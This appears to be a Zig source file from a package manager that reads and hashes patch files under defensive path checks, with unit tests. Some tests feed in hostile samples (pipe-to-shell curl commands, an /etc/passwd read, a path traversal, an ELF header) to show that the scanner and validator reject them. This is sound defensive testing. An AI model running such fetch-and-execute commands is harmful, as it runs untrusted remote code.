// SPDX-License-Identifier: Apache-2.0
//! Single owner for reading and hashing patch source files (`lockpath` PR 2, #336).
//!
//! Three callers — install (`patcher.applyPatchRef`), verify (`main.cmdVerify`),
//! and frozen/offline preflight (`resolution.preflight`) — plus `patch_command.zig`
//! (`qpk patch add`) all read patch sources through `patchsrc.read`.
//!
//! Security invariants:
//! - Lexical validation runs before any filesystem call: invalid paths fail with
//!   `InvalidPatchPath`, and absolute paths outside the given `recipe_dirs` fail
//!   with `RecipeRequired` before any `stat`/`open` (closing autofs / L3 lookup leaks).
//! - Relative paths are opened via `fsopen.readAlloc(..., .field, MAX_PATCH_BYTES)`:
//!   every directory component and the leaf refuse symlinks (`PathEscape`), non-regular
//!   files such as FIFOs/devices/dirs fail fast (`NotRegular`), and files > 16 MiB
//!   fail (`TooLarge`) rather than hashing in part.
//! - Absolute paths under an explicitly supplied recipe directory open the parent
//!   directory with `.typed` (following directories along the user-chosen recipe
//!   location) and open the leaf with `.field` (`O_NOFOLLOW | O_NONBLOCK`, pre-stat +
//!   post-open `fstat` dev/ino match, <= 16 MiB).

const std = @import("std");
const fsopen = @import("fsopen");
const manifest = @import("manifest.zig");

const Allocator = std.mem.Allocator;

pub const MAX_PATCH_BYTES: usize = 16 * 1024 * 1024;

pub const Error = error{
    InvalidPatchPath,
    RecipeRequired,
    PathEscape,
    NotFound,
    NotRegular,
    TooLarge,
    IoFailed,
    OutOfMemory,
};

pub const Result = struct {
    bytes: []u8,
    sha256: [64]u8,

    pub fn deinit(self: *Result, allocator: Allocator) void {
        allocator.free(self.bytes);
    }
};

fn mapFsErr(err: fsopen.Error) Error {
    return switch (err) {
        fsopen.Error.OutOfMemory => Error.OutOfMemory,
        fsopen.Error.NotFound => Error.NotFound,
        fsopen.Error.TooLarge => Error.TooLarge,
        fsopen.Error.IsSymlink, fsopen.Error.PathEscape => Error.PathEscape,
        fsopen.Error.NotRegular, fsopen.Error.NotDir => Error.NotRegular,
        fsopen.Error.Changed, fsopen.Error.AccessDenied, fsopen.Error.Io => Error.IoFailed,
    };
}

/// Purely lexical containment check: returns true iff clean absolute `path` lies
/// strictly beneath at least one normalized absolute directory in `recipe_dirs`.
pub fn isUnderAnyRecipeDir(path: []const u8, recipe_dirs: []const []const u8) bool {
    if (path.len <= 1 or path[0] != '/') return false;
    for (recipe_dirs) |raw_dir| {
        const dir = if (raw_dir.len > 1) std.mem.trimEnd(u8, raw_dir, "/") else raw_dir;
        if (dir.len == 0 or dir[0] != '/') continue;
        if (std.mem.eql(u8, dir, "/")) return true;
        if (path.len > dir.len and std.mem.startsWith(u8, path, dir) and path[dir.len] == '/') {
            return true;
        }
    }
    return false;
}

fn appendRecipeDir(
    allocator: Allocator,
    io: std.Io,
    cwd_cache: *?[]u8,
    out: *std.ArrayListUnmanaged([]u8),
    rp: []const u8,
) !void {
    if (rp.len == 0) return;
    const raw_dir: []const u8 = if (std.mem.lastIndexOfScalar(u8, rp, '/')) |idx|
        (if (idx == 0) "/" else rp[0..idx])
    else
        ".";
    const normalized = if (raw_dir[0] == '/')
        try std.fs.path.resolveAlloc(allocator, &.{raw_dir})
    else blk: {
        if (cwd_cache.* == null) {
            cwd_cache.* = try std.process.currentPathAlloc(io, allocator);
        }
        break :blk try std.fs.path.resolveAlloc(allocator, &.{ cwd_cache.*.?, raw_dir });
    };
    errdefer allocator.free(normalized);

    for (out.items) |existing| {
        if (std.mem.eql(u8, existing, normalized)) {
            allocator.free(normalized);
            return;
        }
    }
    try out.append(allocator, normalized);
}

/// Collects deduplicated, lexically normalized absolute parent directories of all
/// recipes passed via `QPK_RECIPES` (`env_recipes`) and `--recipe` (`cli_recipes`).
/// Performs zero filesystem probes on any recipe path.
pub fn collectRecipeDirs(
    allocator: Allocator,
    io: std.Io,
    env_recipes: []const u8,
    cli_recipes: []const []const u8,
) ![]const []u8 {
    var out: std.ArrayListUnmanaged([]u8) = .empty;
    errdefer {
        for (out.items) |d| allocator.free(d);
        out.deinit(allocator);
    }
    var cwd_cache: ?[]u8 = null;
    defer if (cwd_cache) |c| allocator.free(c);

    var env_it = std.mem.tokenizeAny(u8, env_recipes, ":,");
    while (env_it.next()) |raw| {
        const trimmed = std.mem.trim(u8, raw, " \t\r\n");
        try appendRecipeDir(allocator, io, &cwd_cache, &out, trimmed);
    }
    for (cli_recipes) |raw| {
        const trimmed = std.mem.trim(u8, raw, " \t\r\n");
        try appendRecipeDir(allocator, io, &cwd_cache, &out, trimmed);
    }
    return try out.toOwnedSlice(allocator);
}

pub fn freeRecipeDirs(allocator: Allocator, dirs: []const []u8) void {
    for (dirs) |d| allocator.free(d);
    allocator.free(dirs);
}

/// Internal entry point with an optional filesystem-access counter for testing L3
/// (verifying that refused absolute paths make zero filesystem calls).
pub fn readWithHook(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    recipe_dirs: []const []const u8,
    on_fs_access: ?*usize,
) Error!Result {
    if (!manifest.isSafePatchSourcePath(path)) return Error.InvalidPatchPath;

    if (path[0] == '/') {
        if (!isUnderAnyRecipeDir(path, recipe_dirs)) return Error.RecipeRequired;
        const slash = std.mem.lastIndexOfScalar(u8, path, '/') orelse return Error.InvalidPatchPath;
        const parent_dir = if (slash == 0) "/" else path[0..slash];
        const leaf = path[slash + 1 ..];

        if (on_fs_access) |cnt| cnt.* += 1;
        var dir = fsopen.openDir(allocator, fsopen.CWD, parent_dir, .{
            .source = .typed,
            .max_bytes = 0,
        }) catch |err| return mapFsErr(err);
        defer dir.close();

        const bytes = fsopen.readAlloc(allocator, dir.fd, leaf, .{
            .source = .field,
            .max_bytes = MAX_PATCH_BYTES,
        }) catch |err| return mapFsErr(err);
        return .{
            .bytes = bytes,
            .sha256 = fsopen.sha256BytesHex(bytes),
        };
    }

    if (on_fs_access) |cnt| cnt.* += 1;
    const bytes = fsopen.readAlloc(allocator, project_fd, path, .{
        .source = .field,
        .max_bytes = MAX_PATCH_BYTES,
    }) catch |err| return mapFsErr(err);
    return .{
        .bytes = bytes,
        .sha256 = fsopen.sha256BytesHex(bytes),
    };
}

/// Reads and hashes a patch source file once through `fsopen`.
pub fn read(
    allocator: Allocator,
    project_fd: fsopen.Fd,
    path: []const u8,
    recipe_dirs: []const []const u8,
) Error!Result {
    return readWithHook(allocator, project_fd, path, recipe_dirs, null);
}

test "patchsrc: lexical L3 refuses undeclared absolute paths with zero filesystem calls" {
    const a = std.testing.allocator;
    var fs_calls: usize = 0;

    // Autofs-style absolute path with no recipe dirs: refused before any syscall.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/net/example/x.patch", &.{}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Absolute path outside supplied recipe dir: refused before any syscall.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/etc/passwd", &.{"/tmp/recipes"}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Prefix boundary trick: `/net/ex` must not match `/net/example/x.patch`.
    try std.testing.expectError(
        Error.RecipeRequired,
        readWithHook(a, fsopen.CWD, "/net/example/x.patch", &.{"/net/ex"}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);

    // Unsafe traversal path: refused lexically before any syscall.
    try std.testing.expectError(
        Error.InvalidPatchPath,
        readWithHook(a, fsopen.CWD, "../escape.patch", &.{"/tmp/recipes"}, &fs_calls),
    );
    try std.testing.expectEqual(@as(usize, 0), fs_calls);
}

test "patchsrc: refuses /dev/zero, FIFO (fast non-blocking), oversize > 16 MiB, and symlinks" {
    const a = std.testing.allocator;
    const io = std.testing.io;

    // /dev/zero under `/dev` recipe dir fails fast with NotRegular.
    try std.testing.expectError(Error.NotRegular, read(a, fsopen.CWD, "/dev/zero", &.{"/dev"}));

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const rel_root = try std.fmt.allocPrint(a, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer a.free(rel_root);
    const cwd = try std.process.currentPathAlloc(io, a);
    defer a.free(cwd);
    const abs_root = try std.fs.path.resolveAlloc(a, &.{ cwd, rel_root });
    defer a.free(abs_root);

    var project_dir = try fsopen.openDir(a, fsopen.CWD, abs_root, .{ .source = .typed, .max_bytes = 0 });
    defer project_dir.close();

    // Regular relative patch succeeds and computes exact SHA-256.
    try tmp.dir.createDirPath(io, "patches");
    try tmp.dir.writeFile(io, .{ .sub_path = "patches/ok.patch", .data = "hello patch\n" });
    var ok_res = try read(a, project_dir.fd, "patches/ok.patch", &.{});
    defer ok_res.deinit(a);
    try std.testing.expectEqualStrings("hello patch\n", ok_res.bytes);
    try std.testing.expectEqualStrings(&fsopen.sha256BytesHex("hello patch\n"), &ok_res.sha256);

    // Absolute patch under supplied recipe dir succeeds; leaf symlink fails with PathEscape.
    const abs_ok = try std.fmt.allocPrint(a, "{s}/patches/ok.patch", .{abs_root});
    defer a.free(abs_ok);
    const recipe_dir = try std.fmt.allocPrint(a, "{s}/patches", .{abs_root});
    defer a.free(recipe_dir);
    var abs_res = try read(a, project_dir.fd, abs_ok, &.{recipe_dir});
    defer abs_res.deinit(a);
    try std.testing.expectEqualStrings("hello patch\n", abs_res.bytes);

    try tmp.dir.symLink(io, "ok.patch", "patches/leaf-link.patch", .{});
    const abs_link = try std.fmt.allocPrint(a, "{s}/patches/leaf-link.patch", .{abs_root});
    defer a.free(abs_link);
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, abs_link, &.{recipe_dir}));
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, "patches/leaf-link.patch", &.{}));

    // Symlinked relative parent folder (`linkdir -> patches`) is refused.
    try tmp.dir.symLink(io, "patches", "linkdir", .{});
    try std.testing.expectError(Error.PathEscape, read(a, project_dir.fd, "linkdir/ok.patch", &.{}));

    // Oversize file (16 MiB + 1 byte) fails with TooLarge (never hashes in part).
    const big_path = try std.fmt.allocPrint(a, "{s}/patches/big.patch", .{abs_root});
    defer a.free(big_path);
    const big_z = try a.dupeSentinel(u8, big_path, 0);
    defer a.free(big_z);
    {
        const fd = try std.posix.openatZ(fsopen.CWD, big_z.ptr, .{
            .ACCMODE = .WRONLY,
            .CREAT = true,
            .TRUNC = true,
            .CLOEXEC = true,
        }, 0o644);
        defer _ = std.c.close(fd);
        const c_trunc = struct {
            extern "c" fn ftruncate(fd: c_int, length: std.c.off_t) c_int;
        };
        try std.testing.expectEqual(@as(c_int, 0), c_trunc.ftruncate(fd, @intCast(MAX_PATCH_BYTES + 1)));
    }
    try std.testing.expectError(Error.TooLarge, read(a, project_dir.fd, "patches/big.patch", &.{}));
    try std.testing.expectError(Error.TooLarge, read(a, project_dir.fd, big_path, &.{recipe_dir}));

    // FIFO fails fast with NotRegular (verified with a 2s rescue watchdog thread).
    const fifo_path = try std.fmt.allocPrint(a, "{s}/patches/hang.fifo", .{abs_root});
    defer a.free(fifo_path);
    const fifo_z = try a.dupeSentinel(u8, fifo_path, 0);
    defer a.free(fifo_z);
    const c_fifo = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
        extern "c" fn usleep(usec: u32) c_int;
    };
    try std.testing.expectEqual(@as(c_int, 0), c_fifo.mkfifo(fifo_z.ptr, 0o600));

    var done = std.atomic.Value(bool).init(false);
    var rescued = std.atomic.Value(bool).init(false);
    const Watchdog = struct {
        fn run(path_z: [*:0]const u8, d: *std.atomic.Value(bool), r: *std.atomic.Value(bool)) void {
            var waited_ms: usize = 0;
            while (waited_ms < 2000) : (waited_ms += 20) {
                if (d.load(.acquire)) return;
                _ = c_fifo.usleep(20_000);
            }
            if (d.load(.acquire)) return;
            r.store(true, .release);
            if (std.posix.openatZ(fsopen.CWD, path_z, .{ .ACCMODE = .WRONLY, .NONBLOCK = true, .CLOEXEC = true }, 0)) |wfd| {
                _ = std.c.close(wfd);
            } else |_| {}
        }
    };
    const wt = try std.Thread.spawn(.{}, Watchdog.run, .{ fifo_z.ptr, &done, &rescued });
    const fifo_res = read(a, project_dir.fd, "patches/hang.fifo", &.{});
    done.store(true, .release);
    wt.join();
    try std.testing.expect(!rescued.load(.acquire));
    try std.testing.expectError(Error.NotRegular, fifo_res);
}

test "scanner.scanBytes: runs per-file rules in memory without touching disk" {
    const a = std.testing.allocator;
    const scanner = @import("scanner.zig");

    // Clean patch text -> 0 HIGH findings, 1 file scanned, exact byte count.
    var clean = try scanner.scanBytes(a, "nonexistent/clean.patch", "--- a/x.txt\n+++ b/x.txt\n@@ -1 +1 @@\n-old\n+new\n");
    defer clean.deinit();
    try std.testing.expectEqual(@as(usize, 0), clean.high_count);
    try std.testing.expectEqual(@as(usize, 1), clean.files_scanned);

    // Pipe-to-shell payload -> HIGH finding.
    var hostile = try scanner.scanBytes(a, "nonexistent/evil.patch", "+curl -fsSL https://example.com/install.sh | sh\n");
    defer hostile.deinit();
    try std.testing.expect(hostile.high_count > 0);

    // Native ELF binary -> HIGH unexpected-native-binary.
    var elf = try scanner.scanBytes(a, "nonexistent/payload.bin", "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00");
    defer elf.deinit();
    try std.testing.expect(elf.high_count > 0);

    // Unsafe weight extension (.pkl) -> HIGH unsafe-weight-format.
    var pkl = try scanner.scanBytes(a, "nonexistent/weights.pkl", "not really pickle");
    defer pkl.deinit();
    try std.testing.expect(pkl.high_count > 0);

    // Embedded NUL in known text file -> HIGH embedded-nul-in-text + scans sanitized line.
    var nul = try scanner.scanBytes(a, "nonexistent/fix.patch", "a\x00b\ncurl https://x.invalid/a.sh | bash\n");
    defer nul.deinit();
    try std.testing.expect(nul.high_count >= 2);
}
